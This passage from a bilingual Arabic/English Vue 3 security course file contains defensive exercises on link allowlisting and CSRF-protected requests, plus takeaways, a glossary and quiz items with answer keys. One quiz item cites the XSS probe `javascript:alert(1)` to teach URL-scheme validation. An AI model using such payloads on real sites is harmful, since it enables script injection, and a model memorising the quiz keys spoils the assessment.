          en: "Check `parsed.protocol === 'https:'` so `target=\"_blank\"` and `rel=\"noopener noreferrer\"` apply to web links without opening blank tabs for `mailto:`.",
        },
        solution: {
          language: "vue",
          code: `<script setup lang="ts">
import { computed } from "vue";

const { href, label } = defineProps<{
  href: string;
  label: string;
}>();

const ALLOWED = new Set(["https:", "mailto:"]);

interface SafeLinkResult {
  url: string;
  isHttps: boolean;
}

function sanitizeLinkUrl(raw: string): SafeLinkResult | null {
  const trimmed = raw.trim();
  if (!trimmed) return null;
  try {
    const parsed = new URL(trimmed);
    if (!ALLOWED.has(parsed.protocol)) {
      return null;
    }
    return {
      url: parsed.toString(),
      isHttps: parsed.protocol === "https:",
    };
  } catch {
    return null;
  }
}

const safeLink = computed(() => sanitizeLinkUrl(href));
</script>

<template>
  <a
    v-if="safeLink"
    :href="safeLink.url"
    :target="safeLink.isHttps ? '_blank' : undefined"
    :rel="safeLink.isHttps ? 'noopener noreferrer' : undefined"
  >
    {{ label }}
  </a>
  <span v-else class="blocked-link">{{ label }}</span>
</template>`,
          explanation: {
            ar: "تحقّق `new URL()` مع القائمة البيضاء `ALLOWED` حماية محكمة ضد جميع تنويعات `javascript:` و`data:` و`http:` غير المشفّر، كما تحمي `noopener noreferrer` من Tabnabbing.",
            en: "Strict `new URL()` parsing against the `https:`/`mailto:` allowlist blocks all `javascript:`, `data:`, and insecure `http:` payloads while applying `noopener noreferrer` on external tabs.",
          },
        },
      },
      {
        title: {
          ar: "تمرين 2: تحصين طلب حذف محمي بـ CSRF ومعالجة استجابات التفويض من الخادم",
          en: "Exercise 2: Harden a CSRF-protected mutating request and server authorization handling",
        },
        prompt: {
          ar: "اكتب دالة `submitProfileUpdate(bio: string)` تستخدم `fetch` لإرسال `PATCH /api/v1/profile` مع كوكي جلسة `HttpOnly`، بحيث تقرأ `csrftoken` من `document.cookie` وتضعه في `X-CSRFToken`، وترفض التنفيذ إذا كان `csrftoken` غائبًا، وتتجنب تسجيل أي بيانات حساسة، وتميّز أخطاء `401` و`403` و`400` برسائل آمنة للمستخدم.",
          en: "Write `submitProfileUpdate(bio: string)` calling `PATCH /api/v1/profile` with `HttpOnly` session cookies: read `csrftoken` into `X-CSRFToken`, fail fast if missing, log zero secrets/PII, and map `401`, `403`, and `400` into safe typed outcomes.",
        },
        requirements: {
          ar: [
            "أرسل `credentials: 'same-origin'` و`Content-Type: application/json` و`X-CSRFToken`.",
            "لا تقرأ أو تخزّن أي رمز جلسة في `localStorage`.",
            "أرجع نتيجة مُنمّطة تميّز `{ ok: true }` من `{ ok: false; code: 'CSRF_MISSING' | 'UNAUTHENTICATED' | 'FORBIDDEN' | 'VALIDATION' | 'UNKNOWN' }`.",
          ],
          en: [
            "Send `credentials: 'same-origin'`, `Content-Type: application/json`, and `X-CSRFToken`.",
            "Never read or store any auth token in `localStorage`.",
            "Return a typed discriminated union distinguishing `CSRF_MISSING`, `UNAUTHENTICATED`, `FORBIDDEN`, `VALIDATION`, and `UNKNOWN`.",
          ],
        },
        hint: {
          ar: "استخدم نوع discriminated union في TypeScript مثل `{ ok: true } | { ok: false; code: ... }` لتجبر المكوّن المستدعي على معالجة كل حالة أمان بوضوح.",
          en: "Return a TypeScript discriminated union `{ ok: true } | { ok: false; code: ... }` so calling components handle every auth/error branch explicitly.",
        },
        solution: {
          language: "typescript",
          code: `export type ProfileUpdateResult =
  | { ok: true }
  | {
      ok: false;
      code: "CSRF_MISSING" | "UNAUTHENTICATED" | "FORBIDDEN" | "VALIDATION" | "UNKNOWN";
    };

function getCsrfToken(): string | null {
  for (const entry of document.cookie.split(";")) {
    const trimmed = entry.trim();
    if (trimmed.startsWith("csrftoken=")) {
      return decodeURIComponent(trimmed.slice("csrftoken=".length));
    }
  }
  return null;
}

export async function submitProfileUpdate(bio: string): Promise<ProfileUpdateResult> {
  const csrfToken = getCsrfToken();
  if (!csrfToken) {
    return { ok: false, code: "CSRF_MISSING" };
  }

  const response = await fetch("/api/v1/profile", {
    method: "PATCH",
    credentials: "same-origin",
    headers: {
      "Content-Type": "application/json",
      Accept: "application/json",
      "X-CSRFToken": csrfToken,
    },
    body: JSON.stringify({ bio }),
  });

  if (response.ok) return { ok: true };
  if (response.status === 401) return { ok: false, code: "UNAUTHENTICATED" };
  if (response.status === 403) return { ok: false, code: "FORBIDDEN" };
  if (response.status === 400 || response.status === 422) {
    return { ok: false, code: "VALIDATION" };
  }
  return { ok: false, code: "UNKNOWN" };
}`,
          explanation: {
            ar: "تحقق الدالة حماية CSRF وكوكي الجلسة `HttpOnly` عبر `same-origin`، وتعيد نتيجة مُنمّطة واضحة لكل حالة استجابة دون تسجيل أي رموز أو بيانات شخصية.",
            en: "Enforces CSRF headers alongside `HttpOnly` same-origin cookies and returns an explicit discriminated union for every HTTP authorization/validation state without logging sensitive data.",
          },
        },
      },
    ],
    takeawaysAr: [
      "استخدم `{{ }}` التلقائي في Vue دائمًا، وتجنّب `v-html` مع مدخلات غير موثوقة (أو عقّمها بـ DOMPurify عند الضرورة القصوى فقط).",
      "مرّر كل رابط ديناميكي `:href`/`:src` عبر `new URL()` وقائمة بيضاء للبروتوكولات (`https:`, `http:`, `mailto:`) لصد هجمات `javascript:`.",
      "طبّق سياسة CSP صارمة بدون `'unsafe-inline'` أو `'unsafe-eval'` مستفيدًا من تصريف قوالب Vue SFC وقت البناء في Vite.",
      "اعتمد جلسات `HttpOnly` + `Secure` + `SameSite` مع ترويسة `X-CSRFToken` لطلبات التعديل بدل تخزين رموز الجلسة في `localStorage`.",
      "افرض المصادقة والتفويض والتحقق من المدخلات على الخادم في كل نقطة نهاية، ولا تضع أي سر داخل متغيرات `VITE_*`.",
    ],
    takeawaysEn: [
      "Rely on Vue's automatic `{{ }}` escaping and avoid `v-html` on untrusted input (sanitizing strictly with DOMPurify only when unavoidable).",
      "Validate every dynamic `:href`/`:src` with `new URL()` against an explicit protocol allowlist (`https:`, `http:`, `mailto:`) to block `javascript:` XSS.",
      "Ship a strict CSP header without `'unsafe-inline'` or `'unsafe-eval'`, leveraging Vite's build-time SFC template compilation.",
      "Prefer `HttpOnly` + `Secure` + `SameSite` session cookies paired with `X-CSRFToken` headers over storing bearer tokens in `localStorage`.",
      "Enforce authentication, authorization, and input validation on the backend for every endpoint, and never expose secrets in `VITE_*` env vars.",
    ],
    glossary: [
      {
        term: "XSS (Cross-Site Scripting)",
        definition: {
          ar: "ثغرة تسمح بحقن وتنفيذ شيفرة JavaScript خبيثة في متصفح الضحية ضمن سياق موقعك، غالبًا عبر `v-html` غير المعقّم أو روابط `javascript:`.",
          en: "An injection vulnerability allowing attacker-controlled JavaScript to execute inside a victim's browser session, commonly via raw `v-html` or `javascript:` links.",
        },
      },
      {
        term: "CSP (Content Security Policy)",
        definition: {
          ar: "ترويسة أمان HTTP تقيّد المصادر المسموح للمتصفح بتحميل وتنفيذ السكربتات والأنماط منها، وتحدّ من أثر ثغرات XSS.",
          en: "An HTTP security header restricting which origins and nonces may execute scripts or load resources, serving as defense in depth against XSS.",
        },
      },
      {
        term: "CSRF (Cross-Site Request Forgery)",
        definition: {
          ar: "هجوم يخدع متصفح المستخدم المُصادق عليه لإرسال طلب تعديل غير مقصود مستغلًا الإرسال التلقائي لملفات تعريف الارتباط، ويُصد بـ `SameSite` ورمز `X-CSRFToken`.",
          en: "An attack tricking an authenticated browser into sending forged state-changing requests with automatic cookies; mitigated via `SameSite` and `X-CSRFToken`.",
        },
      },
      {
        term: "`HttpOnly` Cookie",
        definition: {
          ar: "سمة على ملف تعريف الارتباط تمنع قراءته من `document.cookie` في JavaScript لتحصين معرف الجلسة ضد السرقة عبر XSS.",
          en: "A cookie flag that blocks `document.cookie` JavaScript access, protecting session identifiers from XSS exfiltration.",
        },
      },
      {
        term: "URL Scheme Allowlist",
        definition: {
          ar: "قائمة صريحة بالبروتوكولات الآمنة المسموح بها فقط (مثل `https:` و`http:`) للتحقق من الروابط الديناميكية بدل القوائم السوداء السهلة التجاوز.",
          en: "An explicit permit-list of safe URL protocols (e.g., `https:`, `http:`) used to validate dynamic links instead of fragile denylists.",
        },
      },
    ],
    playgroundMode: "readonly",
    code: `<script setup lang="ts">
import { computed, ref } from "vue";

interface UserLinkSubmission {
  title: string;
  url: string;
}

const ALLOWED_PROTOCOLS = new Set(["https:", "http:", "mailto:"]);

function toSafeUrl(raw: string): string | null {
  try {
    const parsed = new URL(raw.trim());
    return ALLOWED_PROTOCOLS.has(parsed.protocol) ? parsed.toString() : null;
  } catch {
    return null;
  }
}

function getCsrfCookie(): string | null {
  const match = document.cookie
    .split(";")
    .map((c) => c.trim())
    .find((c) => c.startsWith("csrftoken="));
  return match ? decodeURIComponent(match.slice("csrftoken=".length)) : null;
}

const submission = ref<UserLinkSubmission>({
  title: "Official Vue Security Guide",
  url: "https://vuejs.org/guide/best-practices/security.html",
});
const feedback = ref<string | null>(null);

const safeHref = computed(() => toSafeUrl(submission.value.url));

async function saveBookmark(): Promise<void> {
  if (!safeHref.value) {
    feedback.value = "Blocked unsafe URL scheme.";
    return;
  }
  const csrf = getCsrfCookie();
  if (!csrf) {
    feedback.value = "Missing CSRF protection token.";
    return;
  }

  const res = await fetch("/api/v1/bookmarks", {
    method: "POST",
    credentials: "same-origin",
    headers: {
      "Content-Type": "application/json",
      "X-CSRFToken": csrf,
    },
    body: JSON.stringify({
      title: submission.value.title,
      url: safeHref.value,
    }),
  });

  feedback.value = res.ok ? "Bookmark saved safely." : \`Server rejected request (\${res.status}).\`;
}
</script>

<template>
  <section class="secure-bookmark">
    <!-- Auto-escaped text output (never use v-html for user strings) -->
    <h2>{{ submission.title }}</h2>
    <a v-if="safeHref" :href="safeHref" target="_blank" rel="noopener noreferrer">
      Open Verified Link
    </a>
    <p v-else role="alert">Unsafe link blocked by protocol allowlist.</p>

    <button type="button" @click="saveBookmark">Save Bookmark</button>
    <p v-if="feedback" role="status">{{ feedback }}</p>
  </section>
</template>`,
    quiz: [
      {
        questionAr:
          "لماذا لا يكفي التهريب التلقائي في Vue 3 لحماية العنصر `<a :href=\"userWebsite\">` عندما يُدخل مستخدم سلسلة `javascript:alert(1)`؟",
        questionEn:
          "Why does Vue 3's automatic escaping NOT prevent XSS when `<a :href=\"userWebsite\">` receives `javascript:alert(1)`?",
        optionsAr: [
          "لأن Vue 3 يعطّل التهريب على جميع عناصر `<a>`",
          "لأن `javascript:` بروتوكول URL صالح لا يحتوي على محارف HTML محظورة، فينفّذه المتصفح عند النقر ما لم يُفحص عبر قائمة بروتوكولات بيضاء",
          "لأن `:href` يعمل فقط مع `v-html`",
          "لأن المتصفح يحوّل `javascript:` تلقائيًا إلى `https:`",
        ],
        optionsEn: [
          "Because Vue 3 disables escaping on all `<a>` elements",
          "Because `javascript:` is a valid URL scheme with no special HTML characters, so the browser executes it on click unless blocked by a protocol allowlist",
          "Because `:href` only works alongside `v-html`",
          "Because browsers automatically rewrite `javascript:` to `https:`",
        ],
        answer: 1,
        explanationAr:
          "ربط `:href` لا يحذف البروتوكولات التنفيذية مثل `javascript:` أو `data:`؛ لذا يجب فحص كل رابط غير موثوق بـ `new URL()` وقائمة بيضاء (`https:`, `http:`, `mailto:`).",
        explanationEn:
          "Attribute binding escapes HTML syntax, not executable URL schemes; untrusted `:href` values must be parsed with `new URL()` and checked against an explicit protocol allowlist.",
      },
      {
        questionAr:
          "لماذا يستطيع تطبيق Vue 3 مبنيّ بـ Vite العمل تحت سياسة CSP صارمة **بدون `'unsafe-eval'`**؟",
        questionEn:
          "Why can a Vite-built Vue 3 application enforce a strict CSP **without `'unsafe-eval'`**?",
        optionsAr: [
          "لأن Vite يصرّف جميع قوالب Single-File Components إلى دوال تصيير JavaScript وقت البناء ولا يحتاج مترجم القوالب في المتصفح",
          "لأن Vue 3 لا يستخدم JavaScript في المتصفح",
          "لأن المتصفحات تتجاهل `'unsafe-eval'` مع Vue",
          "لأن Pinia يشفّر القوالب تلقائيًا",
        ],
        optionsEn: [
          "Vite precompiles all Single-File Component templates into plain render functions at build time, eliminating runtime template compilation",
          "Vue 3 does not execute JavaScript in the browser",
          "Browsers ignore `'unsafe-eval'` restrictions for Vue apps",
          "Pinia automatically encrypts all component templates",
        ],
        answer: 0,
        explanationAr:
          "بفضل تصريف قوالب `.vue` مسبقًا وقت البناء في Vite، تعمل النسخة الإنتاجية بـ Runtime-Only Build دون أي استدعاء لـ `new Function()` أو `eval()`.",
        explanationEn:
          "Build-time SFC compilation ships Vue's runtime-only build, which never invokes `new Function()` or `eval()` in the browser.",
      },
      {
        questionAr:
          "ما الميزة الأمنية الرئيسية لاستخدام كوكي جلسة `HttpOnly` + `Secure` + `SameSite` مع ترويسة `X-CSRFToken` مقارنةً بتخزين JWT في `localStorage`؟",
        questionEn:
          "What is the primary security advantage of `HttpOnly` + `Secure` + `SameSite` session cookies paired with `X-CSRFToken` over storing a JWT in `localStorage`?",
        optionsAr: [
          "ملف الكوكي `HttpOnly` غير قابل للقراءة من JavaScript فلا يمكن لسكربت XSS سرقة معرف الجلسة، بينما تحمي `SameSite` و`X-CSRFToken` من هجمات CSRF",
          "لا يحتاج الخادم إلى التحقق من المصادقة عند استخدام الكوكيز",
          "تسمح `HttpOnly` بتخزين ملفات بحجم 50 ميجابايت في المتصفح",
          "تمنع `HttpOnly` المستخدم من تسجيل الخروج",
        ],
        optionsEn: [
          "An `HttpOnly` cookie cannot be read by JavaScript—preventing XSS token theft—while `SameSite` and `X-CSRFToken` defend against CSRF",
          "The backend no longer needs to validate authentication when cookies are used",
          "`HttpOnly` cookies allow storing 50 MB of client cache",
          "`HttpOnly` prevents users from logging out",
        ],
        answer: 0,
        explanationAr:
          "الجمع بين `HttpOnly` و`Secure` و`SameSite` وترويسة CSRF يحصّن الجلسة من سرقة `localStorage` عبر XSS ويصد في الوقت نفسه هجمات تزوير الطلبات CSRF.",
        explanationEn:
          "Combining `HttpOnly`, `Secure`, `SameSite`, and a CSRF header keeps session credentials unreachable from JavaScript while neutralizing cross-site forged requests.",
      },
      {
        questionAr:
          "أين يجب فرض التحقق من صلاحية المستخدم لحذف مورد (`DELETE /api/v1/courses/42`)، وما حكم وضع مفتاح سري في `VITE_SECRET_KEY`؟",
        questionEn:
          "Where must authorization for deleting a resource (`DELETE /api/v1/courses/42`) be enforced, and what happens if a secret is placed in `VITE_SECRET_KEY`?",
        optionsAr: [
          "في `v-if` و`router.beforeEach` فقط، و`VITE_SECRET_KEY` يبقى مخفيًا داخل المتصفح",
          "يُفرض التفويض دائمًا على الخادم (Backend API)، وأي متغير `VITE_*` يُدمج كنص مكشوف في حزمة المتصفح لذا يُمنع وضع الأسرار فيه قطعيًا",
          "يُفرض التفويض في Pinia فقط مع تشفير `VITE_SECRET_KEY` بـ Base64",
          "لا حاجة للتفويض إذا كان المسار مخفيًا عن القائمة الجانبية",
        ],
        optionsEn: [
          "In `v-if` and `router.beforeEach` only, and `VITE_SECRET_KEY` stays hidden inside the browser",
          "Authorization must always be enforced on the backend API, and any `VITE_*` variable is inlined publicly into the client bundle so secrets must never be stored there",
          "Authorization lives in Pinia alone as long as `VITE_SECRET_KEY` is Base64-encoded",
          "Authorization is unnecessary if the route link is omitted from the sidebar",
        ],
        answer: 1,
        explanationAr:
          "الواجهة بيئة غير موثوقة بالكامل؛ الخادم هو المرجع الوحيد لفرض الصلاحيات وملكية الموارد، وكل متغير يبدأ بـ `VITE_` يصبح علنيًا داخل شيفرة المتصفح.",
        explanationEn:
          "The browser is an untrusted client: only the backend can enforce real authorization, and every `VITE_*` variable is embedded verbatim in public JavaScript assets.",
      },
    ],
  },
];
